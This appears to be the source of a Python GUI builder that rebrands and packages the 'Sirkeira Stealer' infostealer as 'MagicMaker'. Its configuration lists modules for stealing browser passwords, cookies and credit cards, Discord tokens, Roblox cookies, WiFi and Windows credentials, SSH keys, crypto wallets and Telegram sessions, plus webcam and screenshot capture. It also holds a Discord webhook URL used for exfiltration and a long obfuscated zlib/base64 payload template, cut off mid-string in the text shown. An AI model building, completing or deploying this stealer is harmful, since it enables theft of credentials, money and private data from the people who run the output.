# builder.py — MagicMaker Builder  v4
# by Eunyogi
#
# pip install PySide6 PySide6-Fluent-Widgets[full] pyinstaller
# sk.pyw must sit next to this script.
# Run:  python builder.py

import sys, os, re, shutil, subprocess, tempfile, zlib, base64

from PySide6.QtWidgets import (
    QApplication, QWidget, QVBoxLayout, QHBoxLayout,
    QLabel, QFrame, QScrollArea, QFileDialog, QSizePolicy,
    QGridLayout, QTextEdit, QMessageBox,
)
from PySide6.QtCore import Qt, QThread, Signal, QObject, QTimer
from PySide6.QtGui  import QColor, QTextCharFormat, QTextCursor, QFont

from qfluentwidgets import (
    FluentWindow, NavigationItemPosition,
    FluentIcon as FIF,
    CardWidget,
    SwitchButton,
    LineEdit, PushButton, PrimaryPushButton,
    IndeterminateProgressBar,
    BodyLabel, CaptionLabel, StrongBodyLabel, SubtitleLabel,
    InfoBar, InfoBarPosition,
    setTheme, Theme, setThemeColor,
)

# ── constants ─────────────────────────────────────────────────────────────────

TEMPLATE    = "sk.pyw"
ORIG_TOOL   = "Sirkeira Stealer"
ORIG_AUTHOR = "https://t.me/CirqueiraDev"
ORIG_HOOK   = (
    "https://discord.com/api/webhooks/1578073368031142020/"
    "KkQn2-QApO1SUcHOkCUhRDxMVOTGiJ8Y3r18vGpZwDIzyPbdtTeMlwUlG8lNlkWphxNH"
)
ORIG_VER    = "1.5.2"
ORIG_GH     = "https://github.com/CirqueiraDev"
ORIG_CREDIT = "@CirqueiraDev"

DEFAULT_TOOL   = "MagicMaker"
DEFAULT_AUTHOR = "Eunyogi"
DEFAULT_EXE    = "MagicMaker"
DEFAULT_VER    = "1.0.0"

FEATURE_REG = [
    ("browser",      "Browser Data",              "browser"),
    ("discord",      "Discord Tokens",             "creds"),
    ("roblox",       "Roblox Cookies (Browsers)",  "creds"),
    ("roblox_local", "Roblox Local Data",          "creds"),
    ("wifi",         "WiFi Passwords",             "creds"),
    ("creds",        "Windows Credentials",        "creds"),
    ("ssh",          "SSH Keys (~/.ssh)",          "creds"),
    ("screenshot",   "Screenshot",                "system"),
    ("webcam",       "Webcam Capture",             "system"),
    ("sysinfo",      "System Info",               "system"),
    ("software",     "Installed Software",         "system"),
    ("clipboard",    "Clipboard",                  "system"),
    ("interesting",  "Interesting Files",          "files"),
    ("antivirus",    "Antivirus Info",             "files"),
    ("sessions",     "Session Files",              "sessions"),
]

BROWSER_SUBS = [
    ("extentions", "Extensions"),
    ("passwords",  "Passwords"),
    ("cookies",    "Cookies"),
    ("history",    "History"),
    ("downloads",  "Downloads"),
    ("cards",      "Credit Cards"),
]

SESSION_SUBS = [
    ("Wallets",        "Crypto Wallets"),
    ("Game Launchers", "Game Launchers"),
    ("Apps",           "Apps (Telegram)"),
]

METHOD_MAP = {
    "browser":      "Browser_Infos",
    "discord":      "Discord_Tokens",
    "roblox":       "Roblox_Cookies",
    "roblox_local": "Roblox_Local_Data",
    "wifi":         "Wifi_Passwords",
    "creds":        "Credential_Manager",
    "ssh":          "SSH_Keys",
    "screenshot":   "Screenshot",
    "webcam":       "Webcam",
    "sysinfo":      "System_Infos",
    "software":     "Installed_Software",
    "clipboard":    "Clipboard",
    "interesting":  "Interesting_Files",
    "antivirus":    "AntiVirus_Infos",
    "sessions":     "Session_files",
}

GROUP_COLORS = {
    "browser":  "#22d3ee",
    "creds":    "#f472b6",
    "system":   "#4ade80",
    "files":    "#fb923c",
    "sessions": "#a78bfa",
}

# ── embedded template (sk.pyw, zlib+b64) ───────────────────────────────────────
TEMPLATE_DATA = (
    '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'
